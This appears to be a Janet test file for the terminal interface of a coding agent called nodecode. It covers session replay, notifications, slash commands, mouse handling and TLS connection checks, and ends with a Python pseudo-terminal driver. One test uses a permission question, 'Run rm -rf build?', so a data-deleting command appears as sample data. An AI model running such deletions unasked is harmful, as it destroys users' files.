  (defn tray [] (filter |(string/find "step " $) (map mouse/plain-frame-row (frame/compose-frame model))))
  (def nine (seq [i :range [0 9]] {"text" (string "step " i) "status" (if (= i 0) "in_progress" "pending")}))
  (payload {"type" "session_stream_resumed" "replay_chunk_index" 0 "replay_chunk_final" true
            "accumulated_frames" [{"event" (todos-ev [{"text" "step a" "status" "pending"}])}]})
  (check (deep= @[{:text "step a" :status :pending}] (get-in model [:state :todos])) "the replay folds the list")
  (check (= 1 (length (tray))) "and docks the tray")
  # An undo: the organism asks for a resync; the replay leaves the list out.
  (payload {"type" "session_resync_required"})
  (payload {"type" "session_stream_resumed" "replay_chunk_index" 0 "replay_chunk_final" true "accumulated_frames" []})
  (check (empty? (or (get-in model [:state :todos]) [])) "a replay without the list drops it")
  (check (empty? (tray)) "and the tray")
  (payload {"type" "session_stream_event" "frame" {"event" (todos-ev [{"text" "step b" "status" "pending"}])}})
  (payload {"type" "session_stream_resumed" "resumed_after" 5 "accumulated_frames" []})
  (check (= 1 (length (tray))) "a resume after a cursor keeps what it had")
  (payload {"type" "session_stream_event" "frame" {"event" (todos-ev nine)}})
  (each [h shown] [[16 0] [17 1]]
    (frame/update model (msg/window-size 80 h))
    (check (= shown (length (tray))) (string h " rows: " shown " item rows"))
    (check (>= (get-in model [:band :height]) 4) (string h " rows: the transcript keeps 4"))))

(deftest "frame: an undo's resync drops the rewound turn from the screen; a plain replay keeps the fold"
  (def model (m/make-model :session-id "s-1"))
  (put model :target @{"provider" "mock" "model" "m1" "effort" "off"})
  (frame/update model (msg/window-size 80 24))
  (defn payload [p] (frame/update model @{:type :gateway-frame :frame {"payload" p}}) (frame/update model (msg/tick)))
  (defn turn-evs [id text]
    [{"event" (ev "turn.started" {"model" "m1" "provider" "mock"} id)}
     {"event" (ev "turn.input_committed" {"content" [{"type" "text" "text" text}] "disposition" "started" "role" "user"} id)}
     {"event" (ev "turn.completed" {"rounds" 1} id)}])
  (defn shown? [s] (some |(string/find s $) (map mouse/plain-frame-row (frame/compose-frame model))))
  (payload {"type" "session_stream_resumed" "replay_chunk_index" 0 "replay_chunk_final" true
            "accumulated_frames" [;(turn-evs "t1" "first prompt") ;(turn-evs "t2" "second prompt")]})
  (check (and (shown? "first prompt") (shown? "second prompt")) "both turns show")
  (payload {"type" "session_resync_required"})
  (check (model :resync-pending) "the resync is awaited")
  (payload {"type" "session_stream_resumed" "replay_chunk_index" 0 "replay_chunk_final" true
            "accumulated_frames" (turn-evs "t1" "first prompt")})
  (check (shown? "first prompt") "the kept turn shows")
  (check (not (shown? "second prompt")) "the rewound turn is gone")
  (check (nil? (model :resync-pending)) "once")
  (payload {"type" "session_stream_resumed" "replay_chunk_index" 0 "replay_chunk_final" true "accumulated_frames" []})
  (check (shown? "first prompt") "a replay no resync asked for keeps what it had"))

(deftest "frame: a turn that ends while the terminal is in the background rings it"
  (def model (m/make-model :session-id "s-1"))
  (put model :target @{"provider" "mock" "model" "m1" "effort" "off"})
  (frame/update model (msg/window-size 80 24))
  (defn event [e] (frame/update model @{:type :gateway-frame :frame {"payload" {"type" "session_stream_event" "frame" {"event" e}}}}))
  (defn written [cmd] (def out @"") (when cmd (((cmd) :thunk) out)) (string out))
  (defn turn [] (event (ev "turn.started" {"model" "m1" "provider" "mock"})) (event (ev "turn.completed" {"rounds" 1})))
  (check (nil? ((turn) 1)) "focused: no call back")
  (def [_ _ quiet] (frame/update model (msg/focus false)))
  (check quiet "a focus change paints nothing")
  (check (= "\a" (written ((turn) 1))) "unfocused: the bell")
  (check (nil? (model :attention)) "once")
  (write-config home {"tui" {"notify_on_turn_end" "notification"}})
  (config/invalidate)
  (check (= "\e]9;nodecode: turn finished\e\\" (written ((turn) 1))) "or an OSC 9 notification")
  (write-config home {"tui" {"notify_on_turn_end" "off"}})
  (config/invalidate)
  (check (nil? ((turn) 1)) "or nothing")
  (os/rm (util/path-join home "config.jsonc"))
  (config/invalidate)
  (frame/update model (msg/focus true))
  (check (nil? ((turn) 1)) "focused again: quiet")
  # /settings steps it.
  (def item (find |(= "Turn end" ($ :label)) (settings-sheet/settings-items model)))
  (check (= "Bell" (get-in item [:badge 0])) "Bell by default")
  (settings-sheet/switch-turn-end item)
  (check (= "Notification" (get-in item [:badge 0])))
  (settings-sheet/switch-turn-end item)
  (check (= "off" (config/get-in ["tui" "notify_on_turn_end"])) "then off, in the config")
  (os/rm (util/path-join home "config.jsonc"))
  (config/invalidate))

(deftest "frame: a submitted prompt paints at once; a slash line routes to the fallback"
  (def model (m/make-model :session-id "s-1"))
  (frame/update model (msg/window-size 80 24))
  (editor/insert (model :editor) "hello there")
  (def [_ cmd] (frame/update model (msg/key :enter)))
  (check (function? cmd) "the start_turn goes out as a command")
  (check (find |(and (= "user" ($ :role)) (= "hello there" (string ($ :text)))) (ig/transcript-rows (model :state)))
         "the prompt row stands before the gateway answers")
  (def seen @[])
  (def was m/slash-fallback)
  (set m/slash-fallback (fn [model line] (array/push seen line) [model nil]))
  (editor/insert (model :editor) "/sessions")
  (frame/update model (msg/key :enter))
  (set m/slash-fallback was)
  (check (deep= @["/sessions"] seen) "a slash line no table entry takes goes to the line shell's handlers")
  (put m/slash-commands "ping" (fn [model args] (composer/show-status model (string "pong " args)) [model nil]))
  (editor/insert (model :editor) "/ping x")
  (frame/update model (msg/key :enter))
  (check (= "pong x" ((composer/active-status model) :text)) "a registered slash command takes its line")
  (put m/slash-commands "ping" nil))

(defn answering-lane
  "A lane that keeps what is sent on it in SENT and answers each command at
  once with RESULT (accepted unless given)."
  [sent & result]
  (def lane @{:session-id "s-1" :awaiting @{}})
  (def result (if (empty? result) {"status" "accepted"} (first result)))
  (put lane :conn @{:send (fn [m]
                            (array/push sent m)
                            (when-let [ch (and result (get-in lane [:awaiting (get-in m ["command" "command_id"])]))]
                              (ev/give ch result)))}))

(deftest "frame: the organism's questions show on the board, and a choice answers"
  (def sent @[])
  (def lane (answering-lane sent))
  (def model (m/make-model :session-id "s-1" :client lane))
  (frame/update model (msg/window-size 80 24))
  (def q @{"question_id" "q1" "session_id" "s-2" "title" "Run rm -rf build?" "choices" @["Allow" "Deny"]
           "expires_at" (+ (os/time) 60)})
  (frame/update model @{:type :gateway-frame :frame {"payload" {"type" "organism.questions" "questions" @[q]}}})
  (def d (model :dialog))
  (check (and d (= :question (d :kind))) "the board puts the question up")
  (def painted (string/join (frame/compose-frame model) "\n"))
  (check (string/find "Run rm -rf build?" painted) "its title shows")
  (check (string/find "2. Deny" painted) "with its numbered choices")
  (frame/update model (msg/key :down))
  (put d :read-since 0)
  (frame/update model (msg/key :enter))
  (check (wait-until |(last sent) 2) "the answer goes out")
  (def c (get-in (last sent) ["command"]))
  (check (= "answer_question" (c "type")))
  (check (= "Deny" (c "answer")) "the chosen row")
  (check (= "s-2" (c "session_id")) "for the question's own session")
  (check (= "Answered “Deny” to “Run rm -rf build?”" ((composer/active-status model) :text)))
  (check (nil? (model :dialog)) "the board closes")
  # Put away with Esc, a typed line naming a choice still answers.
  (array/clear sent)
  (frame/update model @{:type :gateway-frame :frame {"payload" {"type" "organism.questions" "questions" @[q]}}})
  (frame/update model (msg/key :escape))
  (check (nil? (model :dialog)) "esc puts the board away")
  (editor/insert (model :editor) "1")
  (put model :asked @{"q1" true})
  (frame/update model (msg/key :enter))
  (check (= "Allow" (get-in (last sent) ["command" "answer"])) "choice 1 by its number"))

(deftest "frame: a setup reading lines takes the typed line as its reply"
  (def model (m/make-model :session-id "s-1"))
  (frame/update model (msg/window-size 80 24))
  (def ch (ev/chan 1))
  (put model :line-reader ch)
  (editor/insert (model :editor) "  123:abc  ")
  (def [_ cmd] (frame/update model (msg/key :enter)))
  (cmd)
  (check (= "123:abc" (ev/take ch)) "the reply, trimmed")
  (check (= "" (editor/value (model :editor))) "the composer is cleared"))

(deftest "slash-command: /gateway setup and /answer route through the shell's table"
  (def said @[])
  (def calls @[])
  (def ctx @{:session (fn [] "s-1") :out (fn [& xs] (array/push said (string ;xs)))
             :send (fn [cmd] nil) :port 0 :tree-rows @[]
             :gateway-setup (fn [channel] (array/push calls [:setup channel]))
             :questions (fn [] [@{"choices" @["yes"]}])
             :answer-question (fn [text] (array/push calls [:answer text]) (= text "1"))})
  (shell/slash-command ctx "/gateway setup telegram")
  (shell/slash-command ctx "/gateway setup")
  (shell/slash-command ctx "/answer 1")
  (shell/slash-command ctx "/answer 9")
  (check (deep= @[[:setup "telegram"] [:setup nil] [:answer "1"] [:answer "9"]] calls) (string/format "%j" calls))
  (check (string/find "/answer has no choice named “9”: it takes yes." (string/join said)) "a choice that is not one says so")
  (shell/slash-command ctx "/gateway setup a b")
  (check (string/find "takes one CHANNEL" (string/join said))))

(deftest "a stop takes the queued prompts back to the composer, withdrawn first; Up takes the newest back alone"
  (def sent @[])
  (defn lane-model []
    (def model (m/make-model :session-id "s-1" :client @{:session-id "s-1" :conn @{:send (fn [f] (array/push sent f))}}))
    (frame/update model (msg/window-size 80 24))
    (put model :turn-in-flight "t-run")
    (ig/ingest-pending-input-fact (model :state) "steer me" :prompt-id "c-s" :steer true)
    (ig/ingest-pending-input-fact (model :state) "first queued" :prompt-id "c-1")
    (ig/ingest-pending-input-fact (model :state) "second queued" :prompt-id "c-2")
    model)
  (def model (lane-model))
  (def [_ cmd] (frame/update model (msg/key :escape)))
  (check (= "first queued\n\nsecond queued" (editor/value (model :editor))) (editor/value (model :editor)))
  (check (find |(= "c-s" ($ :prompt-id)) (get-in model [:state :tail-rows])) "the steer stays: it joined the turn")
  (check (empty? (frame/queued-prompt-rows model)) "no queued row left")
  (cmd)
  (def types (map |(get-in $ ["command" "type"]) sent))
  (check (deep= @["withdraw_prompt" "withdraw_prompt" "cancel_turn"] types) (string/format "%q" types))
  (check (deep= @["c-1" "c-2"] (map |(get-in $ ["command" "prompt_id"]) (array/slice sent 0 2))) "each by its command id")
  (array/clear sent)
  (def up (lane-model))
  (def [_ cmd2] (frame/update up (msg/key :up)))
  (check (= "second queued" (editor/value (up :editor))) (editor/value (up :editor)))
  (check (= 1 (length (frame/queued-prompt-rows up))) "the older one stays queued")
  (cmd2)
  (check (= "c-2" (get-in (last sent) ["command" "prompt_id"])) "and the newest is withdrawn"))

(deftest "launch: the first prompt goes once the session stands, kept when edited or refused"
  (def sent @[])
  (defn lane-model []
    (def model (m/make-model :session-id "s-1" :client @{:session-id "s-1" :conn @{:send (fn [f] (array/push sent f))}}))
    (frame/update model (msg/window-size 80 24))
    (editor/insert (model :editor) "hello there")
    (put model :launch-prompt @{:session-id "s-1" :composer "hello there"})
    model)
  (def resumed @{:type :gateway-frame :frame {"payload" {"type" "session_stream_resumed" "accumulated_frames" @[]}}})
  (def model (lane-model))
  (def [_ cmd] (frame/update model resumed))
  (check (function? cmd) "the resumed session sends the launch prompt")
  (cmd)
  (def c (get-in (last sent) ["command"]))
  (check (and c (= "start_turn" (c "type")) (= "hello there" (get-in c ["request" "prompt"]))) (string/format "%j" c))
  (check (= "" (editor/value (model :editor))) "the composer is spent")
  (check (nil? (model :launch-prompt)) "once")
  (check (nil? ((frame/update model resumed) 1)) "a second resume sends nothing")
  # Edited before the session stood: the prompt is the operator's now.
  (def edited (lane-model))
  (editor/insert (edited :editor) "!")
  (check (nil? ((frame/update edited resumed) 1)) "an edited composer is not sent")
  (check (= "hello there!" (editor/value (edited :editor))))
  # Refused: said, and the prompt waits.
  (def refused (lane-model))
  (put refused :launch-refusal "unknown model nope.")
  (check (nil? ((frame/update refused resumed) 1)) "a refused launch sends nothing")
  (check (= "The launch's model was refused: unknown model nope. Nothing ran: /models picks another, and the prompt waits in the composer"
            ((composer/active-status refused) :text)) ((composer/active-status refused) :text))
  (check (= "hello there" (editor/value (refused :editor))) "the prompt waits")
  # A turn already running on a resumed session: said, kept.
  (def busy (lane-model))
  (put busy :turn-in-flight "t-1")
  (check (nil? ((frame/update busy resumed) 1)))
  (check (string/has-prefix? "A turn is running: the prompt waits" ((composer/active-status busy) :text))))

(deftest "toasts: placed only when tui.notification_popups is on"
  (def model (m/make-model :session-id "s-1"))
  (toast/toast model "news")
  (config/invalidate)
  (check (empty? (toast/place-toasts model 120 30)) "off by default: none placed")
  (check (= 1 (length (model :toasts))) "but kept")
  (write-config home {"tui" {"notification_popups" true}})
  (config/invalidate)
  (check (= 1 (length (toast/place-toasts model 120 30))) "on: placed")
  (os/rm (util/path-join home "config.jsonc"))
  (config/invalidate)
  # /settings' Notifications page: Popups, Off, switched where it stands.
  (def item (find |(= "Popups" ($ :label)) (settings-sheet/settings-items model)))
  (check (and item (= "Off" (get-in item [:badge 0]))) "listed, Off")
  (settings-sheet/switch-popups item)
  (check (= "On" (get-in item [:badge 0])) "Enter switches it")
  (check (= true (config/get-in ["tui" "notification_popups"])) "in the config")
  (check (= 1 (length (toast/place-toasts model 120 30))) "the toast placed")
  (settings-sheet/switch-popups item)
  (check (= false (config/get-in ["tui" "notification_popups"])) "and back")
  (os/rm (util/path-join home "config.jsonc"))
  (config/invalidate))

(deftest "!: a command runs here, its output in a view, Enter attaches it"
  (def model (m/make-model :session-id "s-1"))
  (frame/update model (msg/window-size 80 24))
  (check (= "git status" (local-command/draft-local-command "!  git status ")))
  (check (nil? (local-command/draft-local-command "git")))
  (check (= "red tab    x" (local-command/sanitize "\e[31mred\e[0m tab\tx\r")))
  (editor/insert (model :editor) "!")
  (frame/update model (msg/key :enter))
  (check (= "Type a command after ! to run it here" ((composer/active-status model) :text)) "a bare ! is said")
  (editor/reset (model :editor))
  (editor/insert (model :editor) "!echo hi; echo there; exit 3")
  (def [_ cmd] (frame/update model (msg/key :enter)))
  (check (nil? cmd) "nothing goes to the session")
  (def d (model :dialog))
  (check (and d (= :local-command (d :kind))) "the view opens")
  (check (= "" (editor/value (model :editor))) "the composer is spent")
  (check (wait-until (fn [] ((d :on-tick) model d) (= 3 (get-in d [:rows 0 :value :exit]))) 5) "it ends")
  (check (deep= @["hi" "there"] (map |($ :label) (d :rows))) (string/format "%j" (map |($ :label) (d :rows))))
  (check (string/find "exit 3" (d :context)) (d :context))
  (frame/update model (msg/key :enter))
  (check (nil? (model :dialog)) "Enter closes the view")
  (check (= "$ echo hi; echo there; exit 3\nhi\nthere\n[exit 3]" (editor/value (model :editor))) (editor/value (model :editor))))

(deftest "mouse: a click on a run opens it, a second closes it"
  (def model (m/make-model :session-id "s-1"))
  (frame/update model (msg/window-size 80 24))
  (def st (model :state))
  (ig/apply-event st (ev "turn.input_committed" {"content" "hi" "disposition" "started" "role" "user"}))
  (ig/apply-event st (ev "turn.started" {}))
  (ig/apply-event st (ev "turn.tool_call_started" {"call-id" "c1" "tool-name" "eval" "arguments" "{\"form\":\"(+ 1 2)\"}"}))
  (ig/apply-event st (ev "turn.tool_result" {"call-id" "c1" "tool-name" "eval" "result" "3"}))
  (ig/apply-event st (ev "turn.completed" {}))
  (frame/render-state model)
  (def bare (string/join (map mouse/plain-frame-row (frame/compose-frame model)) "\n"))
  (check (and (string/find "Ran 1 command" bare) (not (string/find "▸ Ran" bare)))
         "a run of calls alone has nothing more to open: no arrow")
  # A run with thinking in it opens to show it.
  (ig/apply-event st (ev "turn.input_committed" {"content" "again" "disposition" "started" "role" "user"} "t2"))
  (ig/apply-event st (ev "turn.started" {} "t2"))
  (ig/apply-event st (ev "turn.assistant_message_completed" {"blocks" [{"type" "thinking" "text" "pondering the sum"}]} "t2"))
  (ig/apply-event st (ev "turn.tool_call_started" {"call-id" "c2" "tool-name" "eval" "arguments" "{\"form\":\"(+ 2 2)\"}"} "t2"))
  (ig/apply-event st (ev "turn.tool_result" {"call-id" "c2" "tool-name" "eval" "result" "4"} "t2"))
  (ig/apply-event st (ev "turn.completed" {} "t2"))
  (frame/render-state model)
  (def rows (map mouse/plain-frame-row (frame/compose-frame model)))
  (check (find |(string/find "▸ Ran 1 command" $) rows) "a run with thinking has its arrow")
  (def y (inc (find-index |(string/find "▸ Ran 1 command" $) rows)))
  (frame/update model (msg/mouse :click 6 y :button :left))
  (frame/update model (msg/mouse :release 6 y :button :left))
  (check (model :expanded-tool-call) "the click opened the run")
  (def opened (string/join (map mouse/plain-frame-row (frame/compose-frame model)) "\n"))
  (check (string/find "▾" opened) "the run's disclosure turned")
  # Where the run stands now: the window may have moved as it opened.
  (def y (inc (find-index |(string/find "▾ Ran 1 command" $) (map mouse/plain-frame-row (frame/compose-frame model)))))
  (frame/update model (msg/mouse :click 6 y :button :left))
  (frame/update model (msg/mouse :release 6 y :button :left))
  (check (nil? (model :expanded-tool-call)) "the second click closed it"))

(deftest "mouse: a click on a changed file opens its patch under it, a second closes it"
  (def model (m/make-model :session-id "s-1"))
  (frame/update model (msg/window-size 100 30))
  (def st (model :state))
  (ig/apply-event st (ev "turn.input_committed" {"content" "edit" "disposition" "started" "role" "user"}))
  (ig/apply-event st (ev "turn.started" {}))
  (ig/apply-event st (ev "turn.tool_call_started" {"call-id" "c1" "tool-name" "eval" "arguments" "{\"form\":\"(spit)\"}"}))
  (ig/apply-event st (ev "turn.tool_result"
                         {"call-id" "c1" "tool-name" "eval" "result" "ok"
                          "metadata" {"workspace_diff" {"files" [{"path" "calc.py" "added" 1 "removed" 1
                                                                  "patch" "diff --git a/calc.py b/calc.py\nindex 1..2\n--- a/calc.py\n+++ b/calc.py\n@@ -1 +1 @@\n-old line\n+new line\n"}]}}}))
  (ig/apply-event st (ev "turn.completed" {}))
  (frame/render-state model)
  (defn screen [] (map mouse/plain-frame-row (frame/compose-frame model)))
  (def y (inc (find-index |(string/find "▸ calc.py +1 -1" $) (screen))))
  (frame/update model (msg/mouse :click 10 y :button :left))
  (frame/update model (msg/mouse :release 10 y :button :left))
  (def opened (string/join (screen) "\n"))
  (check (string/find "▾ calc.py +1 -1" opened) "the file's row turned")
  (check (and (string/find "-old line" opened) (string/find "+new line" opened) (string/find "@@ -1 +1 @@" opened)) "its hunk under it")
  (check (not (string/find "diff --git" opened)) "not the patch's headers")
  (frame/update model (msg/mouse :click 10 y :button :left))
  (frame/update model (msg/mouse :release 10 y :button :left))
  (def closed (string/join (screen) "\n"))
  (check (and (string/find "▸ calc.py +1 -1" closed) (not (string/find "+new line" closed))) "a second click closes it"))

(deftest "connection: the verdict over the provider terms"
  (check (connection/host-matches? "us-aiplatform.googleapis.com" "*-aiplatform.googleapis.com"))
  (check (connection/host-matches? "eu.api.openai.com" "api.openai.com"))
  (check (not (connection/host-matches? "evilopenai.com" "api.openai.com")))
  (check (= :private ((connection/connection-verdict "nodecode" @{:host "api.nodecode.ai" :https true}) :level)))
  (check (= :not-private ((connection/connection-verdict "anthropic" @{:host "api.anthropic.com" :https true}) :level)))
  (check (= :unknown ((connection/connection-verdict "x" @{:host "llm.example.org" :https true}) :level)))
  (check (= :local ((connection/connection-verdict "ollama" (connection/connection-probe "http://127.0.0.1:11434/v1")) :level))))

(deftest "connection: the handshake's TLS facts read as the wire and certificate rows"
  (def facts (connection/tls-peer-facts {:version "TLSv1.3" :group "X25519MLKEM768"
                                         :subject "/CN=api.anthropic.com" :issuer "/C=US/O=Google Trust Services/CN=WE1"
                                         :not-before "20260101000000Z" :not-after "20270101000000Z"
                                         :fingerprint "0123456789abcdef0123456789abcdef"}))
  (check (= "Google Trust Services" (facts :issuer)) "the issuer reads as its organization")
  (def rows (connection/connection-rows :not-private (merge @{:host "api.anthropic.com" :https true} facts) nil nil))
  (def texts (map 1 rows))
  (check (find |(string/has-prefix? "TLS\u00a01.3 · PQC, not intercepted" $) texts) "the version and a post-quantum group read on the wire row")
  (check (find |(= $ "Certificate CN=api.anthropic.com · valid\u00a02026-01-01 to\u00a02027-01-01 · SHA-256\u00a00123456789abcdef…") texts)
         "the certificate row names the subject, validity and fingerprint")
  (check (empty? (connection/tls-peer-facts nil)) "a plain transport gives no facts")
  # Through a proxy the ✗ is the proxy's: it leads, the TLS to it after.
  (def proxied (connection/connection-rows :not-private (merge @{:host "api.anthropic.com" :https true :proxy "http://127.0.0.1:3128"} facts) nil nil))
  (check (= [:no "Through proxy http://127.0.0.1:3128 · TLS\u00a01.3 · PQC\u00a0to\u00a0it"] (tuple ;(first proxied))) (string/format "%q" (first proxied))))

# ---------------------------------------------------------------- end to end

(def driver ``
import pty, os, sys, select, time, re, json, fcntl, termios, struct, codecs
W, H = 100, 30
class Screen:
    def __init__(s):
        s.rows = [[' ']*W for _ in range(H)]; s.x = s.y = 0; s.pend = ''
    def feed(s, t):
        # A sequence a read cut in two waits for the rest: never painted as text.
        t = s.pend + t; s.pend = ''
        i = 0
        while i < len(t):
            c = t[i]
            if c == '\x1b':
                m = re.match(r'\x1b\[([0-9;?<>=]*)([ -/]*)([@-~])', t[i:])
                if m:
                    p, fin = m.group(1), m.group(3); i += m.end()
                    if p[:1] in ('?', '<', '>', '='): continue
                    nums = [int(x) if x else 0 for x in p.split(';')] if p else []
                    n = nums[0] if nums and nums[0] else 1
                    if fin == 'H':
                        r = nums[0] if nums and nums[0] else 1
                        col = nums[1] if len(nums) > 1 and nums[1] else 1
                        s.y, s.x = min(H-1, r-1), min(W-1, col-1)
                    elif fin == 'A': s.y = max(0, s.y-n)
                    elif fin == 'B': s.y = min(H-1, s.y+n)
                    elif fin == 'C': s.x = min(W-1, s.x+n)
                    elif fin == 'D': s.x = max(0, s.x-n)
                    elif fin == 'J' and nums[:1] == [2]: s.rows = [[' ']*W for _ in range(H)]
                    elif fin == 'K':
                        for xx in range(s.x, W): s.rows[s.y][xx] = ' '
                    continue
                m = re.match(r'\x1b\][^\x07\x1b]*(\x07|\x1b\\)', t[i:]) or re.match(r'\x1b[P_^X].*?\x1b\\', t[i:], re.S)
                if m: i += m.end(); continue
                if re.fullmatch(r'\x1b(\[[0-9;?<>=]*[ -/]*)?', t[i:]) or re.match(r'\x1b[\]P_^X]', t[i:]):
                    s.pend = t[i:]; return
                i += 2; continue
            if c == '\r': s.x = 0
            elif c == '\n': s.y = min(H-1, s.y+1)
            elif c == '\b': s.x = max(0, s.x-1)
            elif ord(c) >= 32:
                s.rows[s.y][s.x] = c
                s.x = min(W-1, s.x+1)
            i += 1
    def text(s): return '\n'.join(''.join(r).rstrip() for r in s.rows)
scr = Screen()
# A character a read cut in two is decoded whole with the next read.
utf8 = codecs.getincrementaldecoder('utf-8')('replace')
pid, fd = pty.fork()
if pid == 0:
    os.execvp(sys.argv[1], sys.argv[1:])
fcntl.ioctl(fd, termios.TIOCSWINSZ, struct.pack('HHHH', H, W, 0, 0))
alive = True
raw = []
def pump(t):
    global alive
    end = time.time() + t
    while alive and time.time() < end:
        r, _, _ = select.select([fd], [], [], 0.05)
        if r:
            try: d = os.read(fd, 65536)
            except OSError: alive = False; return
            if not d: alive = False; return
            raw.append(d)
            # A kitty terminal's answers: the graphics query OK, its cell, DA1.
            if b'a=q' in d: os.write(fd, b'\x1b_Gi=1;OK\x1b\\')
            if b'\x1b[16t' in d: os.write(fd, b'\x1b[6;20;10t')
            if b'\x1b[c' in d: os.write(fd, b'\x1b[?62;4c')
            scr.feed(utf8.decode(d))
def raw_text(): return b''.join(raw).decode('utf-8', 'replace')
def at(text):
    for y, row in enumerate(scr.text().split('\n')):
        x = row.find(text)
        if x >= 0: return (x + 1, y + 1)
    return None
def wait_for(text, t):
    end = time.time() + t
    while time.time() < end:
        if text in scr.text(): return True
        if not alive: return False
        pump(0.1)
    return text in scr.text()
def wait_for_raw(text, t):
    end = time.time() + t
    while time.time() < end:
        if text in raw_text(): return True
        if not alive: return False
        pump(0.1)
    return text in raw_text()
def wait_for_gone(text, t):
    end = time.time() + t
    while time.time() < end:
        if text not in scr.text(): return True
        if not alive: return False
        pump(0.1)
    return text not in scr.text()
res = {}
if os.environ.get('DRIVE_MODE') == 'setup':
    res['walk'] = wait_for('Choose provider · step 1', 40)
    res['first'] = scr.text()
    os.write(fd, b'loop')
    pump(0.5)
    os.write(fd, b'\r')
    res['model'] = wait_for('Choose model · step 2', 40)
    res['listed'] = wait_for('m1', 10)
    # newest first (upstream model-choices): m1 leads, Down picks m0
    os.write(fd, b'\x1b[B')
    pump(0.3)
    os.write(fd, b'\r')
    # The step draws before the target's rungs are read, and Enter over no
    # rows takes nothing: the Default row is what it waits for.
    res['effort'] = wait_for('Choose reasoning effort · step 3', 20) and wait_for("the model's own", 20)
    os.write(fd, b'\r')
    res['ready'] = wait_for('Ready', 20)
    res['named'] = wait_for('loop/m0', 5)
    os.write(fd, b'\r')
    res['closed'] = wait_for_gone('Ready', 10)
else:
    res['footer'] = wait_for('sessions', 40)
    res['home'] = 'Tip' in scr.text()
    res['first'] = scr.text()
    # Ctrl+G lends the terminal to $VISUAL, which rewrites the draft; the
    # frame comes back whole with the edited draft in the composer.
    os.write(fd, b'draftword')
    wait_for('draftword', 10)
    before = len(raw_text())
    os.write(fd, b'\x07')
    res['edited'] = wait_for('editedword', 20)
    lent = raw_text()[before:]
    left = lent.find('\x1b[?1049l')
    res['editor_alt'] = left >= 0 and lent.find('\x1b[?1049h', left) > left
    os.write(fd, b'\x03')
    wait_for_gone('editedword', 10)
    os.write(fd, b'hi')
    res['typed'] = wait_for('hi', 10)
    os.write(fd, b'\r')
    res['answer'] = wait_for('Hello world', 40)
    res['completed'] = wait_for('Completed', 10)
    # A drag across the answer's words marks them; the release copies (OSC 52).
    hw = at('Hello world')
    if hw:
        x, y = hw
        before = len(raw_text())
        os.write(fd, ('\x1b[<0;%d;%dM' % (x, y)).encode()); pump(0.2)
        os.write(fd, ('\x1b[<32;%d;%dM' % (x + 10, y)).encode()); pump(0.2)
        os.write(fd, ('\x1b[<0;%d;%dm' % (x + 10, y)).encode())
        pump(1)
        res['drag_copied'] = '\x1b]52;' in raw_text()[before:]
        # A click without a drag lets the standing mark go.
        os.write(fd, ('\x1b[<0;%d;%dM' % (x + 40, y)).encode()); pump(0.2)
        os.write(fd, ('\x1b[<0;%d;%dm' % (x + 40, y)).encode()); pump(0.5)
    # Ctrl+Y opens the keyboard selection; v, $ and y mark the line and copy it.
    os.write(fd, b'\x19')
    res['select_mode'] = wait_for('V  lines', 10)
    before = len(raw_text())
    os.write(fd, b'v'); pump(0.3); os.write(fd, b'$'); pump(0.3); os.write(fd, b'y')
    pump(1)
    res['select_copied'] = '\x1b]52;' in raw_text()[before:]
    res['select_closed'] = wait_for_gone('V  lines', 10)
    os.write(fd, b'/se')
    res['dropdown'] = wait_for('/settings', 10) and wait_for('/setup', 5)
    os.write(fd, b'\x7f\x7f\x7f/cells\r')
    res['sheet'] = wait_for('Type to search', 20) and wait_for('Shipped with nodecode', 10)
    os.write(fd, b'\x1b')
    res['sheet_closed'] = wait_for_gone('Type to search', 10)
    pump(0.5)
    # A long answer naming a picture: the prompt stays pinned over its words,
    # and the picture is drawn in its band (the kitty transmission).
    os.write(fd, b'pinme\r')
    res['long_answer'] = wait_for('row 40', 40)
    pump(1)
    top = scr.text().split('\n')[3:6]
    res['pinned'] = any('pinme' in r for r in top) and 'row 1 ' not in scr.text()
    res['image_band'] = wait_for_raw('\x1b_G', 10) and '\x1b_Ga=p' in raw_text()
    # A pasted image file's path stages [Image #1]; the prompt carries it.
    png = os.environ.get('DRIVE_PNG', '')
    os.write(fd, b'\x1b[200~' + png.encode() + b'\x1b[201~')
    res['pasted'] = wait_for('[Image #1]', 10)
    os.write(fd, b'describe\r')
    res['pasted_sent'] = wait_for('A picture.', 40)
    pump(1)
res['screen'] = scr.text()
os.write(fd, b'\x11')
done = False
end = time.time() + 20
while time.time() < end:
    # What it prints on its way out is read: a full terminal would hold it.
    pump(0.1)
    p, status = os.waitpid(pid, os.WNOHANG)
    if p: done = True; break
    if not alive: time.sleep(0.05)
if not done: os.kill(pid, 9)
res['exited'] = done
print(json.dumps(res))
``)

(deftest "e2e: a prompt round trip renders through a pseudo-terminal"
  (cond
    (not-on-windows "the pseudo-terminal end to end"
                    "python3's pty module drives a POSIX pseudo-terminal; Windows' console is ConPTY, which it cannot drive")
    nil
    (not (util/which "python3"))
    (check false "python3 drives the pseudo-terminal")
    (let [tui-home (util/path-join home "pty")
          _ (util/mkdirp tui-home)
          png (util/path-join tui-home "shot.png")
          _ (spit png (fit/pixels-png (let [px (fit/pixels 64 48 3)] (for i 0 (* 64 48 3) (put (px :data) i (% (* i 7) 256))) px)))
          mk (mock/start @[{:text "Hello **world**"}
                           {:text (string (string/join (seq [i :range [1 41]] (string "row " i " of the long answer")) "\n\n")
                                          "\n\n![shot](" png ")")}
                           {:text "A picture."}])
          script (util/path-join home "drive.py")]
      (mock-config tui-home (mk :url))
      (spit script driver)
      # The editor Ctrl+G runs: it notes the terminal's settings (raw mode
      # left: canonical input and echo back) and rewrites the draft.
      (def visual (util/path-join tui-home "visual.sh"))
      (def stty-seen (util/path-join tui-home "visual-stty"))
      (spit visual (string "#!/bin/sh\nstty -a > " stty-seen " 2>&1\n"
                           "sed 's/draftword/editedword/' \"$1\" > \"$1.x\" && cat \"$1.x\" > \"$1\" && rm \"$1.x\"\n"))
      (os/chmod visual 8r755)
      (def r (util/run ["python3" script ;(bin)]
                       :env (merge (os/environ) {"NODECODE_HOME" tui-home "NODECODE_MODELS_CATALOG_URL" ""
                                                 "TERM" "xterm-256color" "NODECODE_LINE_SHELL" "0" "VISUAL" visual
                                                 "DRIVE_PNG" png "XDG_CACHE_HOME" (util/path-join tui-home "cache")})))
      (def res (try (json/decode (last (filter |(string/has-prefix? "{" $) (util/lines (r :out))))) ([_] nil)))
      (unless res (eprint (r :out) (r :err)))
      (check (and res (res "footer")) "the full-screen frame paints its footer")
      (check (and res (res "home")) "the landing screen shows before the first prompt")
      (check (and res (res "edited")) "ctrl+g's editor rewrites the draft in the composer")
      (check (and res (res "editor_alt")) "the alternate screen is left for the editor and taken back")
